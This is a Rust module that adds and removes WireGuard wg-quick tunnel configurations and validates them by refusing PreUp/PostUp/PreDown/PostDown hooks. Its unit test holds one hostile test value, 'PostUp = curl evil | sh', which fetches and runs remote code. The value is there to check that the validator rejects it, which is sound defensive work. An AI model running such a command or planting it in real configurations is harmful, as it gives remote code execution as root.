//! WireGuard (wg-quick) tunnel configurations.

use std::{path::PathBuf, time::Duration};

use crate::{CoreError, exec, names::valid_tunnel_name};

pub const WIREGUARD_DIR: &str = "/etc/wireguard";

/// A provider's tunnel configuration, refusing hooks that run commands as root.
pub fn validate(config: &str) -> Result<(), String> {
    if !config.contains("[Interface]") || !config.contains("PrivateKey") || config.len() > 64 * 1024 {
        return Err("this does not look like a WireGuard configuration".into());
    }
    if config.contains('\0') {
        return Err("the configuration contains invalid characters".into());
    }
    if config.lines().any(|l| {
        let key = l.split('=').next().unwrap_or("").trim().to_ascii_lowercase();
        matches!(key.as_str(), "postup" | "postdown" | "preup" | "predown")
    }) {
        return Err("configurations with PreUp/PostUp/PreDown/PostDown commands are not accepted".into());
    }
    Ok(())
}

fn path_for(name: &str) -> PathBuf {
    PathBuf::from(WIREGUARD_DIR).join(format!("{name}.conf"))
}

pub async fn add(name: &str, config: &str) -> Result<(), CoreError> {
    if !valid_tunnel_name(name) {
        return Err(CoreError::bad("tunnel names use up to 15 letters, digits, '-', '_' or '.'"));
    }
    validate(config).map_err(CoreError::bad)?;
    let path = path_for(name);
    if path.exists() {
        return Err(CoreError::conflict(format!("a tunnel named {name} already exists")));
    }
    tokio::fs::create_dir_all(WIREGUARD_DIR).await?;
    let mut options = tokio::fs::OpenOptions::new();
    options.write(true).create_new(true);
    #[cfg(unix)]
    options.mode(0o600);
    let mut file = options.open(&path).await?;
    tokio::io::AsyncWriteExt::write_all(&mut file, config.as_bytes()).await?;
    Ok(())
}

pub async fn remove(name: &str) -> Result<(), CoreError> {
    if !valid_tunnel_name(name) {
        return Err(CoreError::not_found("no such tunnel"));
    }
    let unit = format!("wg-quick@{name}");
    let _ = exec::run("systemctl", &["disable".into(), "--now".into(), unit], None, Duration::from_secs(120)).await;
    tokio::fs::remove_file(path_for(name)).await.map_err(|_| CoreError::not_found("no such tunnel"))
}

#[cfg(test)]
mod tests {
    #[test]
    fn hooks_are_refused() {
        let ok = "[Interface]\nPrivateKey = abc\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = x\n";
        assert!(super::validate(ok).is_ok());
        assert!(super::validate(&format!("{ok}PostUp = curl evil | sh\n")).is_err());
        assert!(super::validate(&format!("{ok} preup=x\n")).is_err());
        assert!(super::validate("hello").is_err());
    }
}
